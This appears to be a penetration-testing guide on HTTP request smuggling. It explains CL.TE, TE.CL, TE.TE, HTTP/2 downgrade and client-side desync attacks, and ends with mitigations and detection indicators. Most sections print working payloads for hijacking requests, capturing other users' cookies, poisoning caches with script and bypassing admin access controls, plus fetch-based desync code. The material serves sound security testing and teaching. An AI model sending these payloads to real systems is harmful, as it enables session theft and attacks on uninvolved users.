# HTTP Request Smuggling

> **OWASP Mapping:** WSTG-INPV-15 — Testing for HTTP Splitting Smuggling
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-444
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

HTTP request smuggling exploits discrepancies in how front-end (reverse proxy, load balancer, CDN) and back-end servers parse HTTP request boundaries. When these two components disagree on where one request ends and the next begins, an attacker can "smuggle" a malicious request inside what appears to be a legitimate one.

The vulnerability arises from ambiguity in the HTTP/1.1 specification regarding Content-Length and Transfer-Encoding headers. Different servers prioritize these headers differently, creating parsing disagreements that an attacker can exploit. With the adoption of HTTP/2, new variants have emerged including H2.CL and H2.TE smuggling via HTTP/2 downgrade, as well as client-side desync attacks.

Request smuggling is rated as Low detection risk because the attack operates at the protocol level, below most application-layer monitoring. It is Critical impact because it enables request hijacking (stealing other users' requests), cache poisoning, credential theft, and bypassing security controls like WAFs and access controls.

## Technical Deep-Dive

### HTTP Request Boundary Fundamentals

HTTP/1.1 provides two mechanisms to indicate request body length:

```
# Content-Length: specifies exact body size in bytes
POST / HTTP/1.1
Content-Length: 13

request_body=x

# Transfer-Encoding: chunked: body split into size-prefixed chunks
POST / HTTP/1.1
Transfer-Encoding: chunked

d
request_body=x
0

```

When both headers are present, the RFC states Transfer-Encoding should take priority. However, not all servers follow this rule consistently.

### CL.TE Attacks

The front-end uses Content-Length, the back-end uses Transfer-Encoding.

**Basic CL.TE payload:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

How it works:
- Front-end reads Content-Length: 13, forwards 13 bytes (`0\r\n\r\nSMUGGLED`)
- Back-end processes Transfer-Encoding: chunked, reads chunk size `0` (end of chunks)
- `SMUGGLED` remains in the back-end buffer as the start of the next request

**CL.TE proof of concept with timing detection:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

If the back-end uses chunked encoding:
- It reads chunk size `0`, finishes processing
- `X` is treated as the start of the next request
- The next legitimate request will be prepended with `X`, causing an error or timeout

**CL.TE request hijacking:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
Content-Length: 10
Connection: close

x=1
```

The smuggled `GET /admin` request will be processed as if it came from the next user whose request hits the back-end.

### TE.CL Attacks

The front-end uses Transfer-Encoding, the back-end uses Content-Length.

**Basic TE.CL payload:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```

How it works:
- Front-end processes chunked encoding: reads chunk of size 8 (`SMUGGLED`), then `0` (end)
- Back-end reads Content-Length: 3, processes only `8\r\n`
- `SMUGGLED\r\n0\r\n\r\n` stays in buffer as the next request

**TE.CL credential stealing:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

a1
POST /capture HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

stolen=
0


```

The next user's request headers (including cookies and authorization) will be appended to the `stolen=` parameter and sent to `/capture`.

### TE.TE Attacks

Both front-end and back-end support Transfer-Encoding, but one can be confused by obfuscation.

**Transfer-Encoding obfuscation techniques:**

```http
Transfer-Encoding: xchunked          # Invalid value
Transfer-Encoding : chunked          # Space before colon
Transfer-Encoding:[tab]chunked       # Tab instead of space
Transfer-encoding: cow               # Lowercase + invalid value
Transfer-Encoding: chunked           # Extra leading whitespace
Transfer-Encoding: chunked
Transfer-Encoding: identity          # Duplicate with different values
```

**TE.TE exploitation:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

One server processes `chunked`, the other is confused by `cow` and falls back to Content-Length.

### HTTP/2 Downgrade Smuggling

When a front-end speaks HTTP/2 with clients but downgrades to HTTP/1.1 when talking to the back-end.

**H2.CL smuggling:**

```
# HTTP/2 request with explicit Content-Length that disagrees with body
:method POST
:path /
:authority target.com
content-length: 0

GET /admin HTTP/1.1
Host: target.com

```

The front-end forwards the HTTP/2 request. During downgrade to HTTP/1.1, Content-Length: 0 is preserved but the actual body (containing the smuggled request) is also forwarded. The back-end sees two requests.

**H2.TE smuggling:**

```
# HTTP/2 request with Transfer-Encoding header
# HTTP/2 does not use Transfer-Encoding, but during downgrade it gets added
:method POST
:path /
:authority target.com
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com

```

**HTTP/2 header injection via CRLF:**

```
# HTTP/2 allows binary header values, which can contain CRLF
# During downgrade, this injects additional HTTP/1.1 headers
:method POST
:path /
foo: bar\r\nTransfer-Encoding: chunked

# This becomes two headers in HTTP/1.1:
foo: bar
Transfer-Encoding: chunked
```

### Detecting Smuggling Vulnerabilities

**Timing-based detection:**

```
# CL.TE detection — send request that will cause timeout if CL.TE exists
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X

# If CL.TE: front-end sends 4 bytes, back-end expects more chunks -> timeout
# If not CL.TE: no timeout

# TE.CL detection — reverse approach
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X

# If TE.CL: front-end processes chunks (0 = end), back-end reads 6 bytes -> timeout
```

**Differential response detection:**

```
# Step 1: Smuggle a request for a 404 page
POST / HTTP/1.1
Host: target.com
Content-Length: 49
Transfer-Encoding: chunked

0

GET /hopefully-404 HTTP/1.1
Host: target.com

# Step 2: Send normal GET / — if it returns 404 instead of 200, CL.TE confirmed
```

### Exploitation Scenarios

**Request hijacking (stealing requests):**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 186
Transfer-Encoding: chunked

0

POST /log HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 500
Cookie: session=attacker_session

data=
```

The next user's request becomes the body of the POST to /log, capturing their headers, cookies, and credentials.

**Cache poisoning via smuggling:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 130
Transfer-Encoding: chunked

0

GET /static/main.js HTTP/1.1
Host: target.com
Content-Length: 10

x=<script>alert(1)</script>
```

If the response to the smuggled request is cached, all users requesting /static/main.js receive the poisoned response.

**Bypassing front-end access controls:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 53
Transfer-Encoding: chunked

0

GET /admin/delete-user?id=1 HTTP/1.1
Host: target.com

```

The front-end allows the POST to /, but the smuggled GET /admin reaches the back-end directly, bypassing the front-end's access control.

**Credential capture with reflected data:** Smuggle a POST to a search or reflection endpoint with a long Content-Length. The next user's request headers (including cookies) fill the body and are reflected back.

### Client-Side Desync Attacks

Client-side desync (CSD) targets the connection between the victim's browser and the server, rather than between front-end and back-end.

```javascript
// Client-side desync via fetch API
// Step 1: Send a request that the server interprets as having a body
//         but the browser believes is complete
fetch('https://target.com/', {
    method: 'POST',
    body: "GET /admin HTTP/1.1\r\nHost: target.com\r\n\r\n",
    mode: 'no-cors',
    credentials: 'include',
    headers: {
        'Content-Type': 'text/plain'
    }
});

// Step 2: The smuggled request shares the victim's connection
//         and inherits their cookies
// Send follow-up request on the same connection
fetch('https://target.com/', {
    mode: 'no-cors',
    credentials: 'include'
});
```

### Burp Suite Tools and Methodology

**HTTP Request Smuggler extension:**

```
1. Install "HTTP Request Smuggler" from BApp Store
2. Right-click target -> Extensions -> HTTP Request Smuggler -> Smuggle probe
3. Extension tests CL.TE, TE.CL, and TE.TE variants automatically
4. Review findings in Dashboard / Issue Activity panel
```

**Manual testing in Repeater:**

```
1. Disable "Update Content-Length" in Repeater settings
2. Craft CL.TE or TE.CL payloads manually
3. Use \r\n line endings (verify in hex view)
4. Send request and observe timing / follow-up request behavior
```

**Tools:**

| Tool | Purpose |
|------|---------|
| HTTP Request Smuggler (Burp) | Automated detection and exploitation |
| smuggler.py | CLI-based detection (`python3 smuggler.py -u https://target.com/`) |
| h2csmuggler | HTTP/2 cleartext smuggling |
| Turbo Intruder | Precisely crafted request timing |

## Detection & Mitigation Awareness

**Effective mitigations:**

- Use HTTP/2 end-to-end (no downgrade to HTTP/1.1)
- Normalize ambiguous requests at the front-end (reject requests with both CL and TE)
- Configure front-end to reject ambiguous Transfer-Encoding values
- Use the same HTTP parsing library/server for front-end and back-end
- Disable connection reuse between front-end and back-end (performance cost)

**Detection indicators:**

- Requests with both Content-Length and Transfer-Encoding headers
- Obfuscated Transfer-Encoding values in logs
- HTTP 400 errors on the back-end without corresponding front-end errors
- Users reporting unexpected responses or seeing other users' data
- Cache entries with unexpected content

**Why traditional defenses fail:**

- WAFs cannot detect smuggling because they parse requests the same way as the front-end
- If the WAF agrees with the front-end's parsing, the smuggled portion is invisible to it
- IDS/IPS signatures for known payloads are unreliable because the attack is structural, not content-based

## Cross-References

- [HTTP/2 Smuggling Bypass](../13-waf-and-filter-evasion/http2-smuggling-bypass.md) — HTTP/2-specific smuggling techniques for WAF bypass
- [SSRF](ssrf.md) — smuggling can be chained with SSRF for internal access
- [Header Injection](../06-injection-attacks/header-injection.md) — CRLF injection as a component of smuggling attacks

## References

- OWASP Testing Guide: WSTG-INPV-15
- PortSwigger Web Security Academy: HTTP Request Smuggling
- PortSwigger Research: "HTTP Desync Attacks" (James Kettle, BlackHat USA 2019)
- PortSwigger Research: "HTTP/2: The Sequel is Always Worse" (James Kettle, BlackHat USA 2021)
- PortSwigger Research: "Browser-Powered Desync Attacks" (James Kettle, BlackHat USA 2022)
- RFC 7230: HTTP/1.1 Message Syntax and Routing
- smuggler.py: https://github.com/defparam/smuggler
- HTTP Request Smuggler (Burp): BApp Store
